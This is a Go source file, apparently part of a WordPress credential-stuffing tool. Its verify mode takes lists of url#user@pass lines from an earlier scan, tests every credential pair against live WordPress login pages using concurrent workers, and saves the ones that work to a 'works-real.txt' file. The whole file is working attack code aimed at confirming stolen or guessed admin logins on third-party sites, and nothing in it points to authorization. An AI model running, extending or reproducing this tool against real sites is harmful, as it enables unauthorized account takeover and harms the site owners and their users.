package main

// -mode verify: take a file of url#user@pass lines and keep only the ones that
// really log in. The scanner's success heuristic was historically too generous
// (a theme containing the word "dashboard" is not an admin session), so this is
// the honest pass over an old result file.

import (
	"context"
	"fmt"
	"io"
	"log"
	"os"
	"path/filepath"
	"sync"
	"time"
)

func runVerify(file, single string, conc, timeoutS int, jsonOut bool) {
	// net/http logs idle-connection junk straight to the std logger
	log.SetOutput(io.Discard)
	targets := readTargets(file, single)
	if len(targets) == 0 {
		fmt.Fprintln(os.Stderr, "no targets")
		os.Exit(2)
	}
	if conc < 1 {
		conc = 1
	}
	to := time.Duration(timeoutS) * time.Second

	d := outDir()
	realPath := filepath.Join(d, "works-real.txt")
	f, err := os.OpenFile(realPath, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o644)
	if err != nil {
		fmt.Fprintf(os.Stderr, "cannot write %s: %v\n", realPath, err)
		os.Exit(1)
	}
	defer f.Close()

	prog := newProgress(len(targets), isTTY())
	stop := make(chan struct{})
	prog.startTicker(stop)

	var mu sync.Mutex
	jobs := make(chan string)
	var wg sync.WaitGroup
	var real int

	for i := 0; i < conc; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for t := range jobs {
				login, _, _ := ParseTarget(t)
				if login == "" {
					continue
				}
				base := baseURL(login)
				okUser, okPass, ok := "", "", false
				for _, c := range ParseTargetCandidates(t) {
					s := nextSession()
					if WPLogin(context.Background(), s, base, c.User, c.Pass, to) {
						okUser, okPass, ok = c.User, c.Pass, true
						break
					}
				}
				mu.Lock()
				prog.bump(CheckResult{Status: map[bool]string{true: "success", false: "failed"}[ok]})
				if ok {
					real++
					line := fmt.Sprintf("%s#%s@%s", login, okUser, okPass)
					fmt.Fprintln(f, line)
					if jsonOut {
						fmt.Printf("{\"url\":%q,\"user\":%q,\"pass\":%q}\n", login, okUser, okPass)
					} else {
						fmt.Printf("  %s %-46s %s\n", paint(cGreen, "[+] REAL"), truncate(login, 46), paint(cCyan, okUser+":"+okPass))
					}
				}
				mu.Unlock()
			}
		}()
	}
	for _, t := range targets {
		jobs <- t
	}
	close(jobs)
	wg.Wait()
	close(stop)
	time.Sleep(250 * time.Millisecond)

	fmt.Printf("\n  %s %d checked · %s %d real logins · %s\n",
		paint(cBold+cWhite, "verify:"), len(targets),
		paint(cGreen, "kept"), real, realPath)
}
